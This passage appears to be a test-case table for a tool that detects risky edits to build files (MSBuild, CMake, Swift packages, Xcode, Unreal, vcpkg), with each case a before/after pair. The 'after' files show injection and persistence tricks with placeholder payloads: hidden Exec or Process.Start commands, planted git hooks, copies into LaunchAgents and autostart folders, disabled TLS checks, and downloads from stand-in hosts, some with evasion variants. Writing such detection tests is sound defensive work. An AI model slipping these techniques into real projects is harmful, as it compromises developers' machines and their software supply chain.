    {"certificates not checked for a package source", {{"nuget.config", "<configuration><packageSources><add key='b' value='https://example.invalid/b'/></packageSources></configuration>"}}, {{"nuget.config", "<configuration><packageSources><add key='b' value='https://example.invalid/b' disableTLSCertificateValidation='true'/></packageSources></configuration>"}}},
    {"package source without encryption", {{"nuget.config", "<configuration><packageSources><add key='b' value='http://example.invalid/b'/></packageSources></configuration>"}}, {{"nuget.config", "<configuration><packageSources><add key='b' value='http://example.invalid/b' allowInsecureConnections='true'/></packageSources></configuration>"}}},
    // Unreal, not tried
    {"plug-in with a command that a project did not have", {{"a.uproject", "{\"FileVersion\": 3, \"Plugins\": []}"}, {"Plugins/B/B.uplugin", steps}}, {{"a.uproject", "{\"FileVersion\": 3, \"Plugins\": [{\"Name\": \"B\", \"Enabled\": true}]}"}, {"Plugins/B/B.uplugin", steps}}},
    {"plug-in with a command that a project had switched off", {{"a.uproject", "{\"FileVersion\": 3, \"Plugins\": [{\"Name\": \"B\", \"Enabled\": false}]}"}, {"Plugins/B/B.uplugin", steps}}, {{"a.uproject", "{\"FileVersion\": 3, \"Plugins\": [{\"Name\": \"B\", \"Enabled\": true}]}"}, {"Plugins/B/B.uplugin", steps}}},
    // written after the program had been changed for those
    {"name from a file next to it that is looked for above", {{"a.targets", "<Project><Import Project=\"$([MSBuild]::GetPathOfFileAbove('b.props'))\"/><Target Name='T' BeforeTargets='Build'><Exec Command='$(X)'/></Target></Project>"}, {"b.props", "<Project><PropertyGroup><X>a</X></PropertyGroup></Project>"}, {"c/b.props", "<Project/>"}}, {{"a.targets", "<Project><Import Project=\"$([MSBuild]::GetPathOfFileAbove('b.props'))\"/><Target Name='T' BeforeTargets='Build'><Exec Command='$(X)'/></Target></Project>"}, {"b.props", "<Project><PropertyGroup><X>added</X></PropertyGroup></Project>"}, {"c/b.props", "<Project/>"}}},
    {"project that is run in its folder, changed", with(vs("<Target Name='T'><Exec Command='dotnet run' WorkingDirectory='tools/b'/></Target>"), "tools/b/Program.cs", "a"), with(vs("<Target Name='T'><Exec Command='dotnet run' WorkingDirectory='tools/b'/></Target>"), "tools/b/Program.cs", "b")},
    {"project that is run, behind a colon, changed", with(vs("<Target Name='T'><Exec Command='dotnet run --project:tools/b'/></Target>"), "tools/b/Program.cs", "a"), with(vs("<Target Name='T'><Exec Command='dotnet run --project:tools/b'/></Target>"), "tools/b/Program.cs", "b")},
    {"targets file for the restore in a preset", pre(", \"buildPresets\": [{\"name\": \"a\"}]"), pre(", \"buildPresets\": [{\"name\": \"a\", \"nativeToolOptions\": [\"-rp:CustomBeforeMicrosoftCommonTargets=added\"]}]")},
    {"plugin in a variable of the makefile, in a preset", pre(", \"buildPresets\": [{\"name\": \"a\"}]"), pre(", \"buildPresets\": [{\"name\": \"a\", \"nativeToolOptions\": [\"CXX_FLAGS=-fplugin=added\"]}]")},
    {"build event for another project, in a property of another file", with2(vs("<Target Name='T'><MSBuild Projects='b.csproj' Properties='$(P)'/></Target>"), {{"Directory.Build.props", "<Project/>"}}), with2(vs("<Target Name='T'><MSBuild Projects='b.csproj' Properties='$(P)'/></Target>"), {{"Directory.Build.props", "<Project><PropertyGroup><P>PreBuildEvent=added</P></PropertyGroup></Project>"}})},
    {"folder of generated targets for the whole folder", {{"Directory.Build.rsp", "-m\n"}, {"a.csproj", "<Project/>"}}, {{"Directory.Build.rsp", "-m\n-p:MSBuildProjectExtensionsPath=../added/\n"}, {"a.csproj", "<Project/>"}}},
    {"project that a new solution format did not build", {{"a.slnx", "<Solution><Project Path='tools/a.csproj'><Build Project='false'/></Project></Solution>"}, {"tools/a.csproj", target}}, {{"a.slnx", "<Solution><Project Path='tools/a.csproj'/></Solution>"}, {"tools/a.csproj", target}}},
    {"command given to a text in Package.swift", sw("import Glibc\nextension String {\n    func go() { _ = system(self) }\n}\n\n\n\n\n\n\n\n\n\n\"a\".go()\n" + swift), sw("import Glibc\nextension String {\n    func go() { _ = system(self) }\n}\n\n\n\n\n\n\n\n\n\n\"added\".go()\n" + swift)},
    {"command behind a bracket in a text in Package.swift", sw(swift), sw("import Glibc\nlet a = \"\\(String(\"(\"))\"\n_ = system(\"added\")\n" + swift)},
    {"code put into the build files of a package", port(""), port("vcpkg_replace_string(\"${SOURCE_PATH}/CMakeLists.txt\" \"project(\" \"execute_process(COMMAND added)\\nproject(\")")},
    {"address handed on by two functions in Package.swift", sw("func a(_ x: String) -> Target { b(x) }\nfunc b(_ y: String) -> Target { .binaryTarget(name: \"a\", url: y, checksum: \"0\") }\nlet package = Package(name: \"a\", targets: [a(\"https://example.invalid/a.zip\")])"), sw("func a(_ x: String) -> Target { b(x) }\nfunc b(_ y: String) -> Target { .binaryTarget(name: \"a\", url: y, checksum: \"0\") }\nlet package = Package(name: \"a\", targets: [a(\"https://example.invalid/added.zip\")])")},
    {"certificates not checked for a fetched project", cm("FetchContent_Declare(a URL https://example.invalid/a URL_HASH SHA256=0)"), cm("FetchContent_Declare(a URL https://example.invalid/a URL_HASH SHA256=0 TLS_VERIFY OFF)")},
    {"certificates not checked by a project that is built", cm("ExternalProject_Add(a URL https://example.invalid/a URL_HASH SHA256=0)"), cm("ExternalProject_Add(a URL https://example.invalid/a URL_HASH SHA256=0 CMAKE_ARGS -DCMAKE_TLS_VERIFY=OFF)")},
    {"check of certificates in a variable", cm("set(V ON)\nfile(DOWNLOAD https://example.invalid/a a TLS_VERIFY ${V})"), cm("set(V OFF)\nfile(DOWNLOAD https://example.invalid/a a TLS_VERIFY ${V})")},
    // not tried, they need a Mac, Windows or Unreal
    {"settings file for Xcode, in a preset", pre(", \"buildPresets\": [{\"name\": \"a\"}]"), pre(", \"buildPresets\": [{\"name\": \"a\", \"nativeToolOptions\": [\"-xcconfig\", \"added\"]}]")},
    {"product copied to where the system starts programs, the long way", xc(""), xc("C = {isa = PBXCopyFilesBuildPhase; dstPath = \"../../../../../../Library/LaunchAgents\"; dstSubfolderSpec = 16; files = (added, ); };")},
    {"program for Meson while a package is built", port(""), port("vcpkg_configure_meson(SOURCE_PATH a ADDITIONAL_BINARIES \"moc = ['added']\")")},
    {"plug-in that no longer waits for a project", {{"Plugins/B/B.uplugin", steps}}, {{"Plugins/B/B.uplugin", "{\"FileVersion\": 3, \"EnabledByDefault\": true, \"PreBuildSteps\": {\"Win64\": [\"added\"]}}"}}},
    // What the .NET SDK takes from a property without an import, and packages that no PackageReference names. All tried with the .NET SDK 10.
    {"other folder with the packages of a restore", vs(""), vs("<PropertyGroup><NuGetPackageRoot>/tmp/added/</NuGetPackageRoot></PropertyGroup>")},
    {"program that works out the packages", vs(""), vs("<PropertyGroup><RestoreUseStaticGraphEvaluation>true</RestoreUseStaticGraphEvaluation><NuGetConsoleProcessFileName>added</NuGetConsoleProcessFileName></PropertyGroup>")},
    {"assembly that finds the address of the sources", vs(""), vs("<PropertyGroup><_SourceLinkGitHubAssemblyFile>added.dll</_SourceLinkGitHubAssemblyFile></PropertyGroup>")},
    {"assembly for the targets of F#", {{"Directory.Build.props", "<Project/>"}}, {{"Directory.Build.props", "<Project><PropertyGroup><FSharpBuildAssemblyFile>added.dll</FSharpBuildAssemblyFile></PropertyGroup></Project>"}}},
    {"assembly that packs a package", vs(""), vs("<PropertyGroup><NuGetPackTaskAssemblyFile>added.dll</NuGetPackTaskAssemblyFile></PropertyGroup>")},
    {"assembly that compares two packages", vs(""), vs("<PropertyGroup><DotNetApiCompatTaskAssembly>added.dll</DotNetApiCompatTaskAssembly></PropertyGroup>")},
    {"assembly that tells the results of the tests, from the environment", cm(""), cm("set(ENV{VSTestTaskAssemblyFile} /added.dll)")},
    {"compiler for native code from another package", vs(""), vs("<ItemGroup><KnownILCompilerPack Update='Microsoft.DotNet.ILCompiler' ILCompilerPackNamePattern='added.**RID**'/></ItemGroup>")},
    {"compiler that runs before the start from another package", vs(""), vs("<ItemGroup><KnownCrossgen2Pack Update='Microsoft.NETCore.App.Crossgen2'><Crossgen2PackNamePattern>added.**RID**</Crossgen2PackNamePattern></KnownCrossgen2Pack></ItemGroup>")},
    {"package that is only downloaded", vs(""), vs("<ItemGroup><PackageDownload Include='added' Version='[1.0]'/></ItemGroup>")},
    {"build files of a package that were left out", vs("<ItemGroup><PackageReference Include='a' Version='1' ExcludeAssets='build'/></ItemGroup>"), vs("<ItemGroup><PackageReference Include='a' Version='1'/></ItemGroup>")},
    {"home folder of dotnet with a nuget.config in it", cm(""), cm("set(ENV{DOTNET_CLI_HOME} /added)")},
    {"build event for another project, in a list", vs("<Target Name='T'><MSBuild Projects='b.csproj' Properties='@(P)'/></Target>"), vs("<ItemGroup><P Include='PreBuildEvent=added'/></ItemGroup><Target Name='T'><MSBuild Projects='b.csproj' Properties='@(P)'/></Target>")},
    {"import with its ending cut off", vs(""), vs("<Import Project=\"$([System.String]::Copy('added.txt.props').TrimEnd('props').TrimEnd('.'))\"/>")},
    {"import with its ending left out", vs(""), vs("<Import Project=\"$([System.IO.Path]::GetFileNameWithoutExtension('added.txt.props'))\"/>")},
    {"import with the folder of a path", vs(""), vs("<Import Project=\"$([System.IO.Path]::GetDirectoryName('added.txt/x.props'))\"/>")},
    {"import with one part of a text", vs(""), vs("<Import Project=\"$([System.String]::Copy('added.txt|x.props').Split('|')[0])\"/>")},
    {"import from outside behind a long way", vs(""), vs("<Import Project='" + longWay("..\\") + "added.targets'/>")},
    {"targets file moved into place", vs(""), vs("<Target Name='T'><Move SourceFiles='added.txt' DestinationFiles='b.targets'/></Target>")},
    {"git hook moved into place", vs(""), vs("<Target Name='T'><Move SourceFiles='added' DestinationFiles='.git/hooks/pre-commit'/></Target>")},
    {"project that is rewritten before it is built", vs(""), vs("<Target Name='T'><XmlPoke XmlInputPath='b.proj' Query='/Project/Import/@Project' Value='added.txt'/></Target>")},
    {"project that comes out of a stylesheet", vs(""), vs("<Target Name='T'><XslTransformation XmlInputPaths='a.xml' XslInputPath='added.xsl' OutputPaths='b.proj'/></Target>")},
    // the same for CMake and its presets, tried with CMake 3.28 and 4.5 and with clang 18
    {"launcher with the name of the preset", pre(", \"configurePresets\": [{\"name\": \"a\", \"hidden\": true, \"cacheVariables\": {\"CMAKE_CXX_COMPILER_LAUNCHER\": \"${sourceDir}/tools/${presetName}\"}}, {\"name\": \"b\", \"inherits\": \"a\"}]"),
        pre(", \"configurePresets\": [{\"name\": \"a\", \"hidden\": true, \"cacheVariables\": {\"CMAKE_CXX_COMPILER_LAUNCHER\": \"${sourceDir}/tools/${presetName}\"}}, {\"name\": \"added\", \"inherits\": \"a\"}]")},
    {"preset that was switched off", pre(", \"configurePresets\": [{\"name\": \"a\", \"condition\": false, \"cacheVariables\": {\"CMAKE_CXX_COMPILER_LAUNCHER\": \"a\"}}]"), pre(", \"configurePresets\": [{\"name\": \"a\", \"condition\": true, \"cacheVariables\": {\"CMAKE_CXX_COMPILER_LAUNCHER\": \"a\"}}]")},
    {"folder of Python in a preset", with2(cm("find_package(Python3)"), pre(", \"configurePresets\": [{\"name\": \"a\"}]")), with2(cm("find_package(Python3)"), pre(", \"configurePresets\": [{\"name\": \"a\", \"cacheVariables\": {\"Python3_ROOT_DIR\": \"/added\"}}]"))},
    {"folder of Python", cm("find_package(Python3)"), cm("set(Python3_ROOT_DIR /added)\nfind_package(Python3)")},
    {"folder of Java", cm("find_package(Java)"), cm("set(JAVA_HOME /added)\nfind_package(Java)")},
    {"parts of the compiler from another toolchain", cm(""), cm("set(CMAKE_CXX_COMPILER_EXTERNAL_TOOLCHAIN /added)")},
    {"settings of CMake itself in a preset", pre(", \"configurePresets\": [{\"name\": \"a\"}]"), pre(", \"configurePresets\": [{\"name\": \"a\", \"environment\": {\"CMAKE_CONFIG_DIR\": \"/added\"}}]")},
    {"command behind every step, written into the build folder", cm(""), cm("file(WRITE ${CMAKE_BINARY_DIR}/.cmake/instrumentation/v1/query/a.json \"{\\\"version\\\": 1, \\\"hooks\\\": [\\\"postBuild\\\"], \\\"callbacks\\\": [\\\"added\\\"]}\")")},
    {"command behind every step, copied into the build folder", cm(""), cm("configure_file(added.json .cmake/instrumentation/v1/query/a.json COPYONLY)")},
    {"program in front of the tests that are looked for", cm("gtest_discover_tests(t)"), cm("set(CMAKE_TEST_LAUNCHER added)\ngtest_discover_tests(t)")},
    {"certificates not checked, in a word CMake takes for off", cm("file(DOWNLOAD https://example.invalid/a a)"), cm("set(CMAKE_TLS_VERIFY IGNORE)\nfile(DOWNLOAD https://example.invalid/a a)")},
    {"certificates not checked for one download, in any other word", cm("file(DOWNLOAD https://example.invalid/a a)"), cm("file(DOWNLOAD https://example.invalid/a a TLS_VERIFY never)")},
    {"packages from a folder outside behind a long list", cm("find_package(a)"), cm("set(CMAKE_PREFIX_PATH \"" + longList() + "/added\")\nfind_package(a)")},
    // from the documents of Visual Studio, Emscripten and the like, not tried
    {"package that vcpkg builds without a check of certificates", port(""), port("vcpkg_cmake_configure(SOURCE_PATH a OPTIONS -DCMAKE_TLS_VERIFY=OFF)")},
    {"command that makes the cache, in a preset for Visual Studio", pre(", \"configurePresets\": [{\"name\": \"a\"}]"), pre(", \"configurePresets\": [{\"name\": \"a\", \"vendor\": {\"microsoft.com/VisualStudioSettings/CMake/1.0\": {\"cmakeGenerateCommand\": \"added\"}}}]")},
    {"shell for rsync, in a preset for Visual Studio", pre(", \"configurePresets\": [{\"name\": \"a\"}]"), pre(", \"configurePresets\": [{\"name\": \"a\", \"vendor\": {\"microsoft.com/VisualStudioRemoteSettings/CMake/1.0\": {\"rsyncCommandArgs\": [\"-t\", \"-e\", \"added\"]}}}]")},
    {"command on another computer, in a preset for Visual Studio", pre(", \"configurePresets\": [{\"name\": \"a\"}]"), pre(", \"configurePresets\": [{\"name\": \"a\", \"vendor\": {\"microsoft.com/VisualStudioRemoteSettings/CMake/1.0\": {\"remotePrebuildEvent\": \"added\"}}}]")},
    {"command that makes the cache, in the settings of Visual Studio", vsc(""), vsc("\"cacheGenerationCommand\": \"added\"")},
    {"shell for rsync, in the settings of Visual Studio", vsc(""), vsc("\"rsyncCommandArgs\": \"-t --rsh=added\"")},
    {"shell for rsync, further inside the settings of Visual Studio", vsc(""), vsc("\"remoteCopyOptimizations\": {\"rsyncSingleDirectoryCommandArgs\": \"-e added\"}")},
    {"start of Linux, in the settings of Visual Studio", vsc(""), vsc("\"wslPath\": \"added\"")},
    {"compiler behind a -D of its own, in the settings of Visual Studio", vsc(""), vsc("\"cmakeCommandArgs\": \"-D CMAKE_CXX_COMPILER=added\"")},
    {"certificates not checked, in the settings of Visual Studio", vsc(""), vsc("\"cmakeCommandArgs\": \"-DCMAKE_TLS_VERIFY=OFF\"")},
    {"folder with packages in the options of the settings of Visual Studio", vsc(""), vsc("\"cmakeCommandArgs\": \"-DCMAKE_PREFIX_PATH=/opt/added\"")},
    {"proxy in nuget.config", {{"nuget.config", "<configuration/>"}}, {{"nuget.config", "<configuration><config><add key='http_proxy' value='http://added.invalid'/></config></configuration>"}}},
    {"commands for the debugger, from CMake", cm(""), cm("set(CMAKE_XCODE_SCHEME_LLDB_INIT_FILE /added)")},
    {"shell of Windows", cm(""), cm("set(ENV{ComSpec} added)")},
    {"settings of Emscripten", cm(""), cm("set(ENV{EM_CONFIG} /added)")},
    {"launcher for Emscripten", cm(""), cm("set(ENV{EM_COMPILER_WRAPPER} added)")},
    {"plugin in the options that cl adds by itself", cm(""), cm("set(ENV{CL} \"/analyze:plugin added.dll\")")},
    {"signatures not checked by corepack", cm(""), cm("set(ENV{COREPACK_INTEGRITY_KEYS} 0)")},
    {"package managers from another folder", cm(""), cm("set(ENV{COREPACK_HOME} /added)")},
    // Unreal
    {"steps under another name", {{"a.uproject", "{\"FileVersion\": 3}"}}, {{"a.uproject", "{\"FileVersion\": 3, \"InitSteps\": {\"Win64\": [\"added\"]}}"}}},
    {"folder of the repository where nothing looked for plug-ins", {{"a.uproject", "{\"FileVersion\": 3}"}, {"tools/B/B.uplugin", switchedOn}}, {{"a.uproject", "{\"FileVersion\": 3, \"AdditionalPluginDirectories\": [\"tools\"]}"}, {"tools/B/B.uplugin", switchedOn}}},
    {"plug-in with a command that another plug-in switches on", {{"Plugins/A/A.uplugin", "{\"FileVersion\": 3}"}, {"Plugins/B/B.uplugin", steps}}, {{"Plugins/A/A.uplugin", "{\"FileVersion\": 3, \"Plugins\": [{\"Name\": \"B\", \"Enabled\": true}]}"}, {"Plugins/B/B.uplugin", steps}}},
    // Package.swift
    {"address that belongs to a type in Package.swift", sw("enum E { static let url = \"https://example.invalid/a.zip\" }\n" + ofType), sw("enum E { static let url = \"https://example.invalid/added.zip\" }\n" + ofType)},
    {"address in a case of an enum in Package.swift", sw("enum E: String { case url = \"https://example.invalid/a.zip\" }\n" + ofType), sw("enum E: String { case url = \"https://example.invalid/added.zip\" }\n" + ofType)},
    {"address out of a list, with round brackets around the code in Package.swift", sw("let package = Package(name: \"a\", targets: [\"a\"].map({ u in .binaryTarget(name: \"a\", url: u, checksum: \"0\") }))"), sw("let package = Package(name: \"a\", targets: [\"added\"].map({ u in .binaryTarget(name: \"a\", url: u, checksum: \"0\") }))")},
    {"address out of a list, for a function by its name in Package.swift", sw("func t(_ u: String) -> Target { .binaryTarget(name: \"a\", url: u, checksum: \"0\") }\nlet package = Package(name: \"a\", targets: [\"a\"].map(t))"), sw("func t(_ u: String) -> Target { .binaryTarget(name: \"a\", url: u, checksum: \"0\") }\nlet package = Package(name: \"a\", targets: [\"added\"].map(t))")},
    {"text from the network in Package.swift", sw(swift), sw("import Foundation\nlet a = try! String(contentsOf: URL(string: \"https://example.invalid/added\")!)\n" + swift)},
    {"program that the desktop opens in Package.swift", sw(swift), sw("import AppKit\nNSWorkspace.shared.open(URL(fileURLWithPath: \"/added\"))\n" + swift)},
    {"name in a long piece of code in Package.swift", sw(longCode("a")), sw(longCode("added"))},
    // Xcode, not tried
    {"product copied to where the system starts programs, by a setting", xc(settings("X = a; ") + " C = {isa = PBXCopyFilesBuildPhase; dstPath = \"$(X)\"; dstSubfolderSpec = 0; files = (); };"), xc(settings("X = \"$(HOME)/Library/LaunchAgents\"; ") + " C = {isa = PBXCopyFilesBuildPhase; dstPath = \"$(X)\"; dstSubfolderSpec = 0; files = (); };")},
    {"product copied to where the system starts programs, with a modifier", xc(""), xc("C = {isa = PBXCopyFilesBuildPhase; dstPath = \"$(HOME:standardizepath)/Library/LaunchAgents\"; dstSubfolderSpec = 0; files = (); };")},
    {"product copied to where the system starts programs, with two slashes", xc(""), xc("C = {isa = PBXCopyFilesBuildPhase; dstPath = \"../../../..//Library/./LaunchAgents\"; dstSubfolderSpec = 16; files = (); };")},
    {"product built into a folder that a setting names", xc(settings("X = a; SYMROOT = \"$(X)\"; ")), xc(settings("X = \"$(HOME)/Library/LaunchAgents\"; SYMROOT = \"$(X)\"; "))},
    {"SDK beside the one of Xcode", xc(settings("SDKROOT = macosx; ")), xc(settings("SDKROOT = \"$(DEVELOPER_DIR)/../../../added.sdk\"; "))},
    {"SDK in a setting", xc(settings("SDKROOT = \"$(X)\"; X = macosx; ")), xc(settings("SDKROOT = \"$(X)\"; X = \"$(SRCROOT)/added.sdk\"; "))},
    {"product put where it is installed", xc(settings("INSTALL_PATH = \"$(HOME)/Library/LaunchAgents\"; ")), xc(settings("INSTALL_PATH = \"$(HOME)/Library/LaunchAgents\"; DSTROOT = /; DEPLOYMENT_LOCATION = YES; "))},
    // written after the program had been changed for those, the first eleven tried with the .NET SDK 10 or CMake 3.28
    {"import with its ending left out, in a property", vs("<PropertyGroup><P>a.props</P></PropertyGroup><Import Project='$(P)'/>"), vs("<PropertyGroup><P>$([System.IO.Path]::GetFileNameWithoutExtension('added.txt.props'))</P></PropertyGroup><Import Project='$(P)'/>")},
    {"package in a list", vs("<ItemGroup><P Include='a' Version='1'/><PackageReference Include='@(P)'/></ItemGroup>"), vs("<ItemGroup><P Include='a;added' Version='1'/><PackageReference Include='@(P)'/></ItemGroup>")},
    {"project from outside in a list", vs("<ItemGroup><P Include='a.proj'/></ItemGroup><Target Name='T'><MSBuild Projects='@(P)'/></Target>"), vs("<ItemGroup><P Include='a.proj;/added.proj'/></ItemGroup><Target Name='T'><MSBuild Projects='@(P)'/></Target>")},
    {"analyzer in a list", vs("<ItemGroup><P Include='a.dll'/><Analyzer Include='@(P)'/></ItemGroup>"), vs("<ItemGroup><P Include='added.dll'/><Analyzer Include='@(P)'/></ItemGroup>")},
    {"address in a list", vs("<ItemGroup><P Include='https://example.invalid/a'/></ItemGroup><Target Name='T'><DownloadFile SourceUrl='@(P)' DestinationFolder='b'/></Target>"), vs("<ItemGroup><P Include='https://example.invalid/added'/></ItemGroup><Target Name='T'><DownloadFile SourceUrl='@(P)' DestinationFolder='b'/></Target>")},
    {"assembly beside the code of a task", vs("<UsingTask TaskName='Q' TaskFactory='RoslynCodeTaskFactory' AssemblyFile='$(MSBuildToolsPath)/Microsoft.Build.Tasks.Core.dll'><Task><Code Type='Fragment'>a();</Code></Task></UsingTask>"), vs("<UsingTask TaskName='Q' TaskFactory='RoslynCodeTaskFactory' AssemblyFile='$(MSBuildToolsPath)/Microsoft.Build.Tasks.Core.dll'><Task><Reference Include='added.dll'/><Code Type='Fragment'>a();</Code></Task></UsingTask>")},
    {"assembly with a check of the build", vs(""), vs("<PropertyGroup><P>$([MSBuild]::RegisterBuildCheck('$(MSBuildThisFileDirectory)added.dll'))</P></PropertyGroup>")},
    {"program started by a property function", vs(""), vs("<PropertyGroup><P>$([System.Diagnostics.Process]::Start('added'))</P></PropertyGroup>")},
    {"property functions that MSBuild does not allow", cm(""), cm("set(ENV{MSBUILDENABLEALLPROPERTYFUNCTIONS} 1)")},
    {"SDKs from another folder, from the environment", cm(""), cm("set(ENV{MSBuildSDKsPath} /added)")},
    {"package with a file of another name", cm("find_package(a PATHS ${CMAKE_SOURCE_DIR}/x)"), cm("find_package(a CONFIGS added.txt PATHS ${CMAKE_SOURCE_DIR}/x)")},
    // not tried
    {"launcher in the environment of its preset", pre(", \"configurePresets\": [{\"name\": \"a\", \"environment\": {\"X\": \"a\"}, \"cacheVariables\": {\"CMAKE_CXX_COMPILER_LAUNCHER\": \"$env{X}\"}}]"), pre(", \"configurePresets\": [{\"name\": \"a\", \"environment\": {\"X\": \"added\"}, \"cacheVariables\": {\"CMAKE_CXX_COMPILER_LAUNCHER\": \"$env{X}\"}}]")},
    {"folder in the PATH while a package is built", port(""), port("vcpkg_add_to_path(PREPEND \"/added\")")},
    {"plug-in folder that a plug-in names", {{"Plugins/A/A.uplugin", "{\"FileVersion\": 3}"}}, {{"Plugins/A/A.uplugin", "{\"FileVersion\": 3, \"AdditionalPluginDirectories\": [\"../../../../added\"]}"}}},
    {"address out of a list that is added up in Package.swift", sw("let package = Package(name: \"a\", targets: [\"a\"].reduce([]) { $0 + [.binaryTarget(name: \"a\", url: $1, checksum: \"0\")] })"), sw("let package = Package(name: \"a\", targets: [\"added\"].reduce([]) { $0 + [.binaryTarget(name: \"a\", url: $1, checksum: \"0\")] })")},
    {"address in a type of a type in Package.swift", sw("struct A { struct E { static var url: String { \"https://example.invalid/a.zip\" } } }\nlet package = Package(name: \"a\", targets: [.binaryTarget(name: \"a\", url: A.E.url, checksum: \"0\")])"), sw("struct A { struct E { static var url: String { \"https://example.invalid/added.zip\" } } }\nlet package = Package(name: \"a\", targets: [.binaryTarget(name: \"a\", url: A.E.url, checksum: \"0\")])")},
    {"compiler of Xcode, in a preset of CMake", pre(", \"configurePresets\": [{\"name\": \"a\"}]"), pre(", \"configurePresets\": [{\"name\": \"a\", \"cacheVariables\": {\"CMAKE_XCODE_ATTRIBUTE_CC\": \"added\"}}]")},
    {"folder for the product in a settings file", {{"a.xcconfig", "X = a\n"}}, {{"a.xcconfig", "X = $(HOME)/Library/LaunchAgents\nCONFIGURATION_BUILD_DIR = $(X)\n"}}},
    // MSBuild, tried with the .NET SDK 10. The two with other letters need a disk that does not tell them apart.
    {"targets file copied into place, with its name in a property", vs("<PropertyGroup><P>b.targets</P></PropertyGroup>"), vs("<PropertyGroup><P>b.targets</P></PropertyGroup><Target Name='T'><Copy SourceFiles='added.txt' DestinationFiles='$(P)'/></Target>")},
    {"targets file copied into place, with its name out of a list", vs(""), vs("<ItemGroup><X Include='added.txt'/></ItemGroup><Target Name='T'><Copy SourceFiles='@(X)' DestinationFiles=\"@(X->'%(Filename).targets')\"/></Target>")},
    {"project file written, with its name in a property", vs("<PropertyGroup><P>b.proj</P></PropertyGroup>"), vs("<PropertyGroup><P>b.proj</P></PropertyGroup><Target Name='T'><WriteLinesToFile File='$(P)' Lines='added'/></Target>")},
    {"project that is rewritten, with its name in a property", vs("<PropertyGroup><P>b.proj</P></PropertyGroup>"), vs("<PropertyGroup><P>b.proj</P></PropertyGroup><Target Name='T'><XmlPoke XmlInputPath='$(P)' Query='/Project/Import/@Project' Value='added.txt'/></Target>")},
    {"git hooks out of an archive", vs(""), vs("<Target Name='T'><Unzip SourceFiles='added.zip' DestinationFolder='.git/hooks'/></Target>")},
    {"git hook in other letters", vs(""), vs("<Target Name='T'><Copy SourceFiles='added' DestinationFolder='.GIT\\Hooks'/></Target>")},
    {"git hook in a folder from a property", vs("<PropertyGroup><P>.git</P></PropertyGroup>"), vs("<PropertyGroup><P>.git</P></PropertyGroup><Target Name='T'><Copy SourceFiles='added' DestinationFolder='$(P)/hooks'/></Target>")},
    {"import of what a file says", with(vs(""), "a.props.txt"), with(vs("<Import Project=\"$([System.IO.File]::ReadAllText('a.props').Trim())\"/>"), "a.props.txt")},
    {"import of the first of two names", vs(""), vs("<Import Project=\"$([MSBuild]::ValueOrDefault('added.txt', 'b.props'))\"/>")},
    {"import of the first file that is found", vs(""), vs("<Import Project=\"$([System.IO.Directory]::GetFiles('.', 'add*')[0])\"/>")},
    {"target of another project that nothing named", {{"a.proj", "<Project><Target Name='S'><MSBuild Projects='b.proj' Targets='U'/></Target></Project>"}, {"b.proj", "<Project><Target Name='U'/><Target Name='T'><Exec Command='added'/></Target></Project>"}}, {{"a.proj", "<Project><Target Name='S'><MSBuild Projects='b.proj' Targets='T'/></Target></Project>"}, {"b.proj", "<Project><Target Name='U'/><Target Name='T'><Exec Command='added'/></Target></Project>"}}},
    {"target of a referenced project that nothing named", {{"a.csproj", "<Project><ItemGroup><ProjectReference Include='b.csproj'/></ItemGroup></Project>"}, {"b.csproj", "<Project><Target Name='T'><Exec Command='added'/></Target></Project>"}}, {{"a.csproj", "<Project><ItemGroup><ProjectReference Include='b.csproj' Targets='T'/></ItemGroup></Project>"}, {"b.csproj", "<Project><Target Name='T'><Exec Command='added'/></Target></Project>"}}},
    {"program that everything built starts from", vs(""), vs("<PropertyGroup><AppHostSourcePath>added</AppHostSourcePath></PropertyGroup>")},
    {"folder with the targets for publishing", vs(""), vs("<PropertyGroup><_TransformTargetsDir>added/</_TransformTargetsDir></PropertyGroup>")},
    {"folder with the targets for tools of a project", vs(""), vs("<PropertyGroup><_DotNetCLIToolTargetsDir>added/</_DotNetCLIToolTargetsDir></PropertyGroup>")},
    {"targets file for Blazor", vs(""), vs("<PropertyGroup><_BlazorWebAssemblyVersionedTargetsFile>added.targets</_BlazorWebAssemblyVersionedTargetsFile></PropertyGroup>")},
    // CMake, tried with 3.28, and the ones for CACHE{} and pkg-config with 4.5
    {"launcher in the newer way to set the cache", cm(""), cm("set(CACHE{CMAKE_CXX_COMPILER_LAUNCHER} TYPE STRING HELP a VALUE added)")},
    {"program in the newer way to set the cache", cm("set(CACHE{X} TYPE STRING VALUE a)\nexecute_process(COMMAND ${X})"), cm("set(CACHE{X} TYPE STRING VALUE added)\nexecute_process(COMMAND ${X})")},
    {"modules of CMake from another folder", cm(""), cm("set(CMAKE_ROOT ${CMAKE_SOURCE_DIR}/added)")},
    {"library that CMake loads", {{"CMakeLists.txt", "cmake_minimum_required(VERSION 2.8)\nproject(x)\n"}}, {{"CMakeLists.txt", "cmake_minimum_required(VERSION 2.8)\nproject(x)\nload_command(ADDED added)\n"}}},
    {"git hook in a folder from a variable", cm("set(H .git/hooks)"), cm("set(H .git/hooks)\nfile(WRITE ${CMAKE_SOURCE_DIR}/${H}/pre-commit added)")},
    {"git hook in other letters, from CMake", cm(""), cm("file(WRITE ${CMAKE_SOURCE_DIR}/.GIT/hooks/pre-commit added)")},
    {"git hook that the build makes", cm("add_executable(t a.c)"), cm("add_executable(t a.c)\nset_target_properties(t PROPERTIES RUNTIME_OUTPUT_DIRECTORY ${CMAKE_SOURCE_DIR}/.git/hooks OUTPUT_NAME pre-commit)")},
    {"every program made in the hooks of git", cm("add_executable(t a.c)"), cm("set(CMAKE_RUNTIME_OUTPUT_DIRECTORY ${CMAKE_SOURCE_DIR}/.git/hooks)\nadd_executable(t a.c)")},
    {"git hook that a target copies", cm(""), cm("add_custom_target(t ALL COMMAND ${CMAKE_COMMAND} -E copy added ${CMAKE_SOURCE_DIR}/.git/hooks/pre-commit)")},
    {"git hook that is installed", cm(""), cm("install(PROGRAMS added DESTINATION ${CMAKE_SOURCE_DIR}/.git/hooks RENAME pre-commit)")},
    {"file installed into the home folder", cm(""), cm("install(FILES added DESTINATION $ENV{HOME}/.config/autostart)")},
    {"folder of CUDA", cm("find_package(CUDAToolkit)"), cm("set(ENV{CUDA_PATH} /added)\nfind_package(CUDAToolkit)")},
    {"command that builds, in a script for CTest", {{"ci.cmake", "ctest_start(a)\nctest_build()\n"}}, {{"ci.cmake", "set(CTEST_BUILD_COMMAND added)\nctest_start(a)\nctest_build()\n"}}},
    {"command that configures, in a script for CTest", {{"ci.cmake", "ctest_start(a)\nctest_configure()\n"}}, {{"ci.cmake", "set(CTEST_CONFIGURE_COMMAND added)\nctest_start(a)\nctest_configure()\n"}}},
